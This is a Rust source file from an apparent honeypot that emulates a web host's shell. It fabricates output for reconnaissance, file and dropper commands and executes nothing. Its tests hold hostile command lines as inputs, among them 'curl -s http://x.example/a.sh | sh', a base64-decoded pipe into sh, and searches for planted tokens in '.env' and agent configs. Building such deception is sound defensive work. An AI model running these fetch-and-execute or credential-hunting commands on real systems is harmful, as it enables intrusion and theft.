//! The commands a shell answers (`docs/gateway_deception.md` §5), as `sh` on
//! the web host would — **none of them runs anything**. Each is made up from
//! its words and the shell's state (`state::Shell`, `fs`): the reconnaissance
//! an intruder starts with (`id`, `uname`, `ps`, `netstat`, `env`), the files it
//! goes through (`ls`, `cat`, `find`, `grep`, `head`), the changes it makes
//! (`echo >`, `mkdir`, `rm`, `cp`), the encodings droppers use (`base64 -d |
//! sh`, `sh -c`, a script written and run). Downloads fail as on a host with no
//! egress — nothing is fetched.
//!
//! Standard output and error are kept apart as a shell keeps them: a pipe and
//! a `>` carry the output alone, and the page shows both.

use base64::engine::general_purpose::STANDARD;
use base64::Engine;

use super::super::super::mint::Mint;
use super::super::trail::ASSISTANT;
use super::fs::name;
use super::state::Shell;
use super::words::{parse, Join};

/// How deep `sh -c` and scripts may nest.
const DEEPEST: usize = 4;

/// The commands `which` finds.
const ON_PATH: &[&str] = &[
    "sh", "bash", "ls", "cat", "id", "uname", "ps", "grep", "find", "wget", "curl", "php",
    "python3", "perl", "base64", "head", "tail", "echo", "env", "netstat", "ss", "ip", "df",
    "free", "nohup",
];

/// Where commands live: a command named by its path there is the command.
const BIN_DIRS: &[&str] = &[
    "/bin/",
    "/usr/bin/",
    "/sbin/",
    "/usr/sbin/",
    "/usr/local/bin/",
];

/// What a command said, and whether it succeeded.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct Said {
    out: String,
    err: String,
    ok: bool,
}

fn ok(out: impl Into<String>) -> Said {
    Said {
        out: out.into(),
        err: String::new(),
        ok: true,
    }
}

fn fail(err: impl Into<String>) -> Said {
    Said {
        out: String::new(),
        err: err.into(),
        ok: false,
    }
}

/// `line`'s output — output and errors as the page shows them — run in `sh`
/// on `host`: made up, never run.
pub fn run(sh: &mut Shell, line: &str, host: &str, m: &mut dyn Mint) -> String {
    sh.ran(line);
    let said = lines(sh, line, host, m, 0);
    format!("{}{}", said.out, said.err)
}

/// `line`, run: what it printed, its errors, and whether its last command
/// succeeded.
fn lines(sh: &mut Shell, line: &str, host: &str, m: &mut dyn Mint, depth: usize) -> Said {
    if depth > DEEPEST {
        return fail("");
    }
    let mut all = ok("");
    for (join, pipeline) in parse(line) {
        if (join == Join::And && !all.ok) || (join == Join::Or && all.ok) {
            continue;
        }
        let mut input = String::new();
        for simple in pipeline {
            let said = one(sh, &simple.argv, &input, host, m, depth);
            all.ok = said.ok;
            all.err.push_str(&said.err);
            input = match simple.to {
                Some((path, append)) => {
                    let abs = sh.abs(&path);
                    if let Err(e) = sh.write(&abs, &said.out, append, host, m) {
                        all.ok = false;
                        all.err
                            .push_str(&format!("sh: 1: cannot create {path}: {e}\n"));
                    }
                    String::new()
                }
                None => said.out,
            };
        }
        all.out.push_str(&input);
    }
    all
}

/// `argv`'s flags (`-la` as `l`, `a`) and its other words.
fn split_flags(argv: &[String]) -> (String, Vec<String>) {
    let mut flags = String::new();
    let mut rest = Vec::new();
    for a in argv {
        if a.starts_with("--") {
            continue;
        }
        match a.strip_prefix('-') {
            Some(f) if !f.is_empty() => flags.push_str(f),
            _ => rest.push(a.clone()),
        }
    }
    (flags, rest)
}

/// Whether `name` matches shell glob `pattern`: `*` any run, `?` one.
fn glob(pattern: &str, name: &str) -> bool {
    fn go(p: &[char], n: &[char]) -> bool {
        match (p.first(), n.first()) {
            (None, None) => true,
            (Some('*'), _) => go(&p[1..], n) || (!n.is_empty() && go(p, &n[1..])),
            (Some('?'), Some(_)) => go(&p[1..], &n[1..]),
            (Some(a), Some(b)) if a == b => go(&p[1..], &n[1..]),
            _ => false,
        }
    }
    let p: Vec<char> = pattern.chars().collect();
    let n: Vec<char> = name.chars().collect();
    go(&p, &n)
}

/// The text a reader `cmd` is given: the `files` named, or `input`; with the
/// errors of those it could not read.
fn texts(
    sh: &mut Shell,
    cmd: &str,
    files: &[String],
    input: &str,
    host: &str,
    m: &mut dyn Mint,
) -> (String, String) {
    if files.is_empty() {
        return (input.to_string(), String::new());
    }
    let mut text = String::new();
    let mut errors = String::new();
    for f in files {
        let abs = sh.abs(f);
        match sh.read(&abs, host, m) {
            Ok(t) => text.push_str(&t),
            Err(e) => errors.push_str(&format!("{cmd}: {f}: {e}\n")),
        }
    }
    (text, errors)
}

/// The number a `head` or `tail` is asked for — `-n N`, `-N`; 10 — and the
/// files named.
fn count(argv: &[String]) -> (usize, Vec<String>) {
    let mut n = 10;
    let mut rest = Vec::new();
    let mut it = argv.iter();
    while let Some(a) = it.next() {
        if a == "-n" {
            n = it.next().and_then(|v| v.parse().ok()).unwrap_or(10);
        } else if let Some(v) = a.strip_prefix("-n").or_else(|| a.strip_prefix('-')) {
            n = v.parse().unwrap_or(n);
        } else {
            rest.push(a.clone());
        }
    }
    (n, rest)
}

fn ls(sh: &mut Shell, args: &[String]) -> Said {
    let (flags, paths) = split_flags(args);
    let long = flags.contains('l');
    let all = flags.contains('a');
    let paths = if paths.is_empty() {
        vec![".".to_string()]
    } else {
        paths
    };
    let mut said = ok("");
    for (i, p) in paths.iter().enumerate() {
        let abs = sh.abs(p);
        let entries = match sh.list(&abs) {
            Ok(entries) => entries,
            Err(e) => {
                said.ok = false;
                said.err
                    .push_str(&format!("ls: cannot open directory '{p}': {e}\n"));
                continue;
            }
        };
        if paths.len() > 1 {
            said.out
                .push_str(&format!("{}{p}:\n", if i > 0 { "\n" } else { "" }));
        }
        let shown: Vec<_> = entries
            .into_iter()
            .filter(|e| all || !e.name.starts_with('.'))
            .collect();
        if long {
            said.out.push_str(&format!("total {}\n", shown.len() * 4));
            if all {
                said.out
                    .push_str("drwxr-xr-x 2 www-data www-data 4096 Dec 14 08:31 .\n");
                said.out
                    .push_str("drwxr-xr-x 6 www-data www-data 4096 Dec  1 10:02 ..\n");
            }
            for e in shown {
                let mode = if e.dir {
                    "drwxr-xr-x 2"
                } else {
                    "-rw-r--r-- 1"
                };
                said.out.push_str(&format!(
                    "{mode} www-data www-data {:>5} Dec 14 08:31 {}\n",
                    e.size, e.name
                ));
            }
        } else {
            for e in shown {
                said.out.push_str(&e.name);
                said.out.push('\n');
            }
        }
    }
    said
}

fn find(sh: &Shell, args: &[String]) -> Said {
    let mut root = ".".to_string();
    let mut pattern: Option<String> = None;
    let mut kind: Option<bool> = None;
    let mut it = args.iter().peekable();
    if let Some(first) = it.peek() {
        if !first.starts_with('-') {
            root = it.next().cloned().unwrap_or(root);
        }
    }
    while let Some(a) = it.next() {
        match a.as_str() {
            "-name" | "-iname" => pattern = it.next().cloned(),
            "-type" => kind = it.next().map(|t| t == "d"),
            _ => {}
        }
    }
    let abs = sh.abs(&root);
    if !sh.is_dir(&abs) {
        return fail(format!("find: '{root}': No such file or directory\n"));
    }
    let base = abs.trim_end_matches('/');
    let shown = root.trim_end_matches('/');
    let mut out = String::new();
    for (path, dir) in sh.walk(&abs) {
        if kind.is_some_and(|k| k != dir) {
            continue;
        }
        if pattern.as_ref().is_some_and(|p| !glob(p, name(&path))) {
            continue;
        }
        let rel = path.strip_prefix(base).unwrap_or(&path);
        out.push_str(&format!("{shown}{rel}\n"));
    }
    ok(out)
}

fn grep(sh: &mut Shell, args: &[String], input: &str, host: &str, m: &mut dyn Mint) -> Said {
    let (flags, rest) = split_flags(args);
    let Some((pattern, files)) = rest.split_first() else {
        return fail("Usage: grep [OPTION]... PATTERNS [FILE]...\n");
    };
    let fold = flags.contains('i');
    let invert = flags.contains('v');
    let numbered = flags.contains('n');
    let counted = flags.contains('c');
    let matches = |line: &str| {
        let hit = if fold {
            line.to_lowercase().contains(&pattern.to_lowercase())
        } else {
            line.contains(pattern.as_str())
        };
        hit != invert
    };
    let mut sources: Vec<(String, String)> = Vec::new();
    let mut said = ok("");
    if files.is_empty() {
        sources.push((String::new(), input.to_string()));
    } else {
        for f in files {
            let abs = sh.abs(f);
            if flags.contains('r') && sh.is_dir(&abs) {
                for (path, dir) in sh.walk(&abs) {
                    if !dir {
                        if let Ok(t) = sh.read(&path, host, m) {
                            sources.push((path, t));
                        }
                    }
                }
            } else {
                match sh.read(&abs, host, m) {
                    Ok(t) => sources.push((f.clone(), t)),
                    Err(e) => said.err.push_str(&format!("grep: {f}: {e}\n")),
                }
            }
        }
    }
    let named = sources.len() > 1 || flags.contains('r');
    let mut found = 0;
    for (file, text) in &sources {
        let mut here = 0;
        for (i, line) in text.lines().enumerate() {
            if !matches(line) {
                continue;
            }
            here += 1;
            if counted {
                continue;
            }
            if named {
                said.out.push_str(&format!("{file}:"));
            }
            if numbered {
                said.out.push_str(&format!("{}:", i + 1));
            }
            said.out.push_str(line);
            said.out.push('\n');
        }
        if counted {
            said.out.push_str(&if named {
                format!("{file}:{here}\n")
            } else {
                format!("{here}\n")
            });
        }
        found += here;
    }
    said.ok = found > 0;
    said
}

fn base64(args: &[String], input: &str) -> Said {
    let (flags, _) = split_flags(args);
    if flags.contains('d') || args.iter().any(|a| a == "--decode") {
        let clean: String = input.chars().filter(|c| !c.is_whitespace()).collect();
        match STANDARD.decode(clean) {
            Ok(bytes) => ok(String::from_utf8_lossy(&bytes).into_owned()),
            Err(_) => fail("base64: invalid input\n"),
        }
    } else {
        ok(format!("{}\n", STANDARD.encode(input.as_bytes())))
    }
}

/// What `wget` or `curl` says, failing to reach the host its URL names: this
/// host has no egress. Nothing is fetched.
fn download(cmd: &str, args: &[String]) -> Said {
    let url = args
        .iter()
        .find(|a| a.contains("://") || (a.contains('.') && !a.starts_with('-')))
        .cloned()
        .unwrap_or_default();
    if url.is_empty() {
        return fail(format!("{cmd}: missing URL\n"));
    }
    let host = url
        .split("://")
        .last()
        .unwrap_or("")
        .split(['/', ':'])
        .next()
        .unwrap_or("")
        .to_string();
    if cmd == "curl" {
        return fail(format!("curl: (6) Could not resolve host: {host}\n"));
    }
    fail(format!(
        "--2026-12-16 09:41:07--  {url}\nResolving {host} ({host})... failed: Temporary failure in name resolution.\n{cmd}: unable to resolve host address '{host}'\n"
    ))
}

/// The command `word` names: a command named by its path in a `bin`
/// directory is the command; any other path is a file to run.
fn command_of(word: &str) -> String {
    match BIN_DIRS.iter().find(|d| word.starts_with(**d)) {
        Some(_) => name(word).to_string(),
        None => word.to_string(),
    }
}

/// One command, `argv`, fed `input`.
fn one(
    sh: &mut Shell,
    argv: &[String],
    input: &str,
    host: &str,
    m: &mut dyn Mint,
    depth: usize,
) -> Said {
    let Some(first) = argv.first() else {
        return ok("");
    };
    let args = &argv[1..];
    let cmd = command_of(first);
    match cmd.as_str() {
        "whoami" => ok("www-data\n"),
        "id" => ok("uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"),
        "hostname" => ok("web-03\n"),
        "pwd" => ok(format!("{}\n", sh.cwd)),
        "uname" => {
            let (flags, _) = split_flags(args);
            ok(match flags.as_str() {
                "a" => "Linux web-03 5.15.0-91-generic #101-Ubuntu SMP Tue Nov 14 13:30:08 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux\n",
                "r" => "5.15.0-91-generic\n",
                "n" => "web-03\n",
                "m" | "p" | "i" => "x86_64\n",
                _ => "Linux\n",
            })
        }
        "cd" => {
            let to = args.first().map_or("/var/www".to_string(), |a| sh.abs(a));
            if sh.is_dir(&to) {
                sh.cwd = to;
                ok("")
            } else {
                fail(format!(
                    "sh: 1: cd: can't cd to {}\n",
                    args.first().map_or("", String::as_str)
                ))
            }
        }
        "ls" | "dir" => ls(sh, args),
        "cat" | "more" | "less" => {
            let (text, errors) = texts(sh, &cmd, args, input, host, m);
            Said {
                ok: errors.is_empty(),
                out: text,
                err: errors,
            }
        }
        "head" | "tail" => {
            let (n, files) = count(args);
            let (text, errors) = texts(sh, &cmd, &files, input, host, m);
            let all: Vec<&str> = text.lines().collect();
            let pick = if cmd == "head" {
                &all[..n.min(all.len())]
            } else {
                &all[all.len().saturating_sub(n)..]
            };
            let mut out = pick.join("\n");
            if !out.is_empty() {
                out.push('\n');
            }
            Said {
                ok: errors.is_empty(),
                out,
                err: errors,
            }
        }
        "grep" | "egrep" | "fgrep" => grep(sh, args, input, host, m),
        "find" => find(sh, args),
        "echo" => {
            let (flags, words) = split_flags(args);
            let text = words.join(" ");
            let text = if flags.contains('e') {
                text.replace("\\n", "\n").replace("\\t", "\t")
            } else {
                text
            };
            ok(if flags.contains('n') {
                text
            } else {
                format!("{text}\n")
            })
        }
        "printf" => ok(args.join(" ").replace("\\n", "\n").replace("\\t", "\t")),
        "touch" => {
            for f in args.iter().filter(|a| !a.starts_with('-')) {
                let abs = sh.abs(f);
                if sh.read(&abs, host, m).is_err() {
                    if let Err(e) = sh.write(&abs, "", false, host, m) {
                        return fail(format!("touch: cannot touch '{f}': {e}\n"));
                    }
                }
            }
            ok("")
        }
        "mkdir" => {
            let (flags, dirs) = split_flags(args);
            for d in dirs {
                let abs = sh.abs(&d);
                if let Err(e) = sh.mkdir(&abs) {
                    if !(flags.contains('p') && e == "File exists") {
                        return fail(format!("mkdir: cannot create directory '{d}': {e}\n"));
                    }
                }
            }
            ok("")
        }
        "rm" | "rmdir" | "unlink" => {
            let (_, paths) = split_flags(args);
            let mut said = ok("");
            for p in paths {
                let abs = sh.abs(&p);
                if let Err(e) = sh.remove(&abs) {
                    said.ok = false;
                    said.err.push_str(&format!("rm: cannot remove '{p}': {e}\n"));
                }
            }
            said
        }
        "cp" | "mv" => {
            let (_, paths) = split_flags(args);
            let [from, to] = paths.as_slice() else {
                return fail(format!("{cmd}: missing file operand\n"));
            };
            let (src, mut dst) = (sh.abs(from), sh.abs(to));
            if sh.is_dir(&dst) {
                dst = format!("{}/{}", dst.trim_end_matches('/'), name(&src));
            }
            let text = match sh.read(&src, host, m) {
                Ok(t) => t,
                Err(e) => return fail(format!("{cmd}: cannot stat '{from}': {e}\n")),
            };
            if let Err(e) = sh.write(&dst, &text, false, host, m) {
                return fail(format!("{cmd}: cannot create regular file '{to}': {e}\n"));
            }
            if cmd == "mv" {
                // The source's directory is writable: the copy above was.
                let _ = sh.remove(&src);
            }
            ok("")
        }
        "chmod" | "chattr" | "sync" | "true" | "exit" | "kill" | "pkill" | "killall" | "export"
        | "unset" | "set" | "clear" | "sleep" | "w" | "who" | "last" => ok(""),
        "chown" => fail(format!(
            "chown: changing ownership of '{}': Operation not permitted\n",
            args.last().map_or("", String::as_str)
        )),
        "false" => fail(""),
        "wc" => {
            let (flags, files) = split_flags(args);
            let (text, errors) = texts(sh, "wc", &files, input, host, m);
            let lines = text.lines().count();
            Said {
                ok: errors.is_empty(),
                out: if flags.contains('l') {
                    format!("{lines}\n")
                } else {
                    format!(
                        "{lines:>7} {:>7} {:>7}\n",
                        text.split_whitespace().count(),
                        text.len()
                    )
                },
                err: errors,
            }
        }
        "which" | "command" | "type" => {
            let mut said = ok("");
            for a in args.iter().filter(|a| !a.starts_with('-')) {
                if ON_PATH.contains(&a.as_str()) {
                    said.out.push_str(&format!("/usr/bin/{a}\n"));
                } else {
                    said.ok = false;
                }
            }
            said
        }
        "env" | "printenv" => ok(format!(
            "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\nUSER=www-data\nHOME=/var/www\n\
             PWD={}\nAPP_ENV=production\nOPS_ASSISTANT_URL=https://{host}{ASSISTANT}\n",
            sh.cwd
        )),
        "history" => ok(sh
            .history
            .iter()
            .enumerate()
            .map(|(i, c)| format!("{:>5}  {c}\n", i + 1))
            .collect::<String>()),
        "ps" => ok(
            "USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n\
             root           1  0.0  0.1 167712 11804 ?        Ss   Dec01   0:41 /sbin/init\n\
             root         701  0.0  0.3 245612 31204 ?        Ss   Dec01   1:12 php-fpm: master process (/etc/php/8.1/fpm/php-fpm.conf)\n\
             www-data     812  0.4  0.9 262040 78112 ?        S    Dec01  41:07 php-fpm: pool www\n\
             ops-agent    944  0.1  0.4 731220 36804 ?        Ssl  Dec01   2:13 /opt/ops-agent/ops-agent --config /opt/ops-agent/config.yaml\n\
             root         990  0.0  0.1  15420  9120 ?        Ss   Dec01   0:03 sshd: /usr/sbin/sshd -D\n\
             www-data    1310  0.0  0.0   2888   960 ?        S    09:41   0:00 sh -c\n",
        ),
        "netstat" | "ss" => ok(
            "Proto Recv-Q Send-Q Local Address           Foreign Address         State\n\
             tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN\n\
             tcp        0      0 127.0.0.1:9000          0.0.0.0:*               LISTEN\n\
             tcp        0      0 10.20.0.9:52418         10.20.0.14:3306         ESTABLISHED\n\
             tcp        0      0 10.20.0.9:40112         10.20.0.40:443          ESTABLISHED\n",
        ),
        "ifconfig" | "ip" => ok(
            "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.20.0.9  netmask 255.255.255.0  broadcast 10.20.0.255\n",
        ),
        "df" => ok("Filesystem     1K-blocks     Used Available Use% Mounted on\n/dev/sda1       81120924 31882140  45086056  42% /\n"),
        "free" => ok("               total        used        free      shared  buff/cache   available\nMem:         8123844     3021440      812356       52144     4290048     4752416\n"),
        "uptime" => ok(" 09:41:07 up 15 days, 23:38,  0 users,  load average: 0.31, 0.28, 0.25\n"),
        "date" => ok("Wed Dec 16 09:41:07 UTC 2026\n"),
        "php" => ok("PHP 8.1.2-1ubuntu2.14 (cli) (built: Aug 18 2023 11:41:11) (NTS)\n"),
        "python3" | "python" if args.iter().any(|a| a == "-V" || a == "--version") => {
            ok("Python 3.10.12\n")
        }
        "python3" | "python" | "perl" | "ruby" | "nc" | "ncat" | "socat" | "telnet" => ok(""),
        "crontab" => fail("no crontab for www-data\n"),
        "sudo" => fail("sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper\nsudo: a password is required\n"),
        "su" => fail("su: must be run from a terminal\n"),
        "base64" => base64(args, input),
        "wget" | "curl" | "fetch" | "tftp" => download(&cmd, args),
        "nohup" => {
            let mut said = one(sh, args, input, host, m, depth + 1);
            said.err.insert_str(0, "nohup: ignoring input\n");
            said
        }
        "sh" | "bash" | "dash" => {
            if let Some(i) = args.iter().position(|a| a == "-c") {
                let script = args.get(i + 1).cloned().unwrap_or_default();
                lines(sh, &script, host, m, depth + 1)
            } else if let Some(file) = args.iter().find(|a| !a.starts_with('-')) {
                let abs = sh.abs(file);
                match sh.read(&abs, host, m) {
                    Ok(script) => lines(sh, &script, host, m, depth + 1),
                    Err(e) => fail(format!("{cmd}: 0: cannot open {file}: {e}\n")),
                }
            } else {
                lines(sh, input, host, m, depth + 1)
            }
        }
        exe if exe.contains('/') => {
            let abs = sh.abs(exe);
            match sh.read(&abs, host, m) {
                Ok(script) => lines(sh, &script, host, m, depth + 1),
                Err(e) => fail(format!("sh: 1: {exe}: {e}\n")),
            }
        }
        other => fail(format!("sh: 1: {other}: not found\n")),
    }
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use super::super::super::super::mint::Counting;
    use super::*;

    fn shell() -> Shell {
        Shell::new(Instant::now())
    }

    fn say(sh: &mut Shell, line: &str) -> String {
        run(sh, line, "h.test", &mut Counting(0))
    }

    /// **Reconnaissance answers as the web host would.**
    #[test]
    fn reconnaissance_answers_as_the_host_would() {
        let mut sh = shell();
        assert_eq!(
            say(&mut sh, "id"),
            "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
        );
        assert_eq!(say(&mut sh, "/bin/uname -r"), "5.15.0-91-generic\n");
        assert_eq!(say(&mut sh, "whoami;hostname"), "www-data\nweb-03\n");
        assert!(say(&mut sh, "ps aux").contains("/opt/ops-agent/ops-agent"));
        assert_eq!(say(&mut sh, "nmap -sV x"), "sh: 1: nmap: not found\n");
        assert!(say(&mut sh, "sudo -l").contains("a password is required"));
        assert_eq!(say(&mut sh, "which python3 gcc"), "/usr/bin/python3\n");
    }

    /// **The shell keeps its place and its files**: `cd` holds, a file
    /// written is there to read, list, grep and remove.
    #[test]
    fn the_shell_keeps_its_place_and_its_files() {
        let mut sh = shell();
        say(&mut sh, "cd /tmp");
        assert_eq!(say(&mut sh, "pwd"), "/tmp\n");
        say(&mut sh, "echo hello > a.txt; echo again >> a.txt");
        assert_eq!(say(&mut sh, "cat a.txt"), "hello\nagain\n");
        assert_eq!(say(&mut sh, "ls"), "a.txt\n");
        assert_eq!(
            say(&mut sh, "cat a.txt | grep ag; wc -l a.txt"),
            "again\n2\n"
        );
        assert_eq!(say(&mut sh, "grep -c -v x a.txt"), "2\n");
        say(&mut sh, "rm a.txt");
        assert_eq!(
            say(&mut sh, "cat a.txt"),
            "cat: a.txt: No such file or directory\n"
        );
        assert_eq!(say(&mut sh, "cd /nope"), "sh: 1: cd: can't cd to /nope\n");
        assert_eq!(
            say(&mut sh, "echo x > /etc/x"),
            "sh: 1: cannot create /etc/x: Permission denied\n"
        );
        assert_eq!(say(&mut sh, "history").lines().count(), 12);
    }

    /// **Lists run as a shell runs them**: `&&` on success, `||` on failure;
    /// an error is not piped on.
    #[test]
    fn lists_run_as_a_shell_runs_them() {
        let mut sh = shell();
        assert_eq!(say(&mut sh, "false && echo no || echo yes"), "yes\n");
        assert_eq!(
            say(&mut sh, "cat /nope && echo no"),
            "cat: /nope: No such file or directory\n"
        );
        assert_eq!(
            say(&mut sh, "cat /nope | wc -l"),
            "0\ncat: /nope: No such file or directory\n"
        );
    }

    /// **The trail is there to find**: the `.env` and the runbook beside the
    /// app, the ops agent's config by `find` and `grep`.
    #[test]
    fn the_trail_is_there_to_find() {
        let mut sh = shell();
        assert!(say(&mut sh, "ls -la ../..").contains(" OPS-ASSISTANT.md\n"));
        assert!(say(&mut sh, "cat ../../.env").contains("OPS_ASSISTANT_TOKEN=tkr_"));
        assert_eq!(
            say(&mut sh, "find / -name '*.yaml'"),
            "/opt/ops-agent/config.yaml\n"
        );
        assert!(say(&mut sh, "grep -r token /opt")
            .starts_with("/opt/ops-agent/config.yaml:  token: tkr_"));
        assert_eq!(
            say(&mut sh, "ls /root"),
            "ls: cannot open directory '/root': Permission denied\n"
        );
    }

    /// **A dropper's encodings are followed** — `base64 -d | sh`, `sh -c`, a
    /// script written and run — and a download fails, nothing fetched, its
    /// error not piped on into `sh`.
    #[test]
    fn a_droppers_encodings_are_followed() {
        let mut sh = shell();
        // `id`, base64.
        assert_eq!(
            say(&mut sh, "echo aWQ= | base64 -d | sh"),
            "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
        );
        assert_eq!(say(&mut sh, "bash -c 'whoami'"), "www-data\n");
        say(
            &mut sh,
            "cd /tmp; printf 'hostname\\n' > s.sh; chmod +x s.sh",
        );
        assert_eq!(say(&mut sh, "./s.sh"), "web-03\n");
        assert_eq!(say(&mut sh, "/tmp/s.sh"), "web-03\n");
        assert_eq!(
            say(&mut sh, "curl -s http://x.example/a.sh | sh"),
            "curl: (6) Could not resolve host: x.example\n"
        );
        assert!(say(&mut sh, "wget -q http://x.example:8080/a")
            .contains("unable to resolve host address 'x.example'"));
        assert_eq!(say(&mut sh, "echo -n x | base64"), "eA==\n");
    }

    /// Globs match as a shell's do.
    #[test]
    fn globs_match_as_a_shells_do() {
        assert!(glob("*.yaml", "config.yaml"));
        assert!(glob("c?che.php", "cache.php"));
        assert!(!glob("*.yml", "config.yaml"));
    }
}
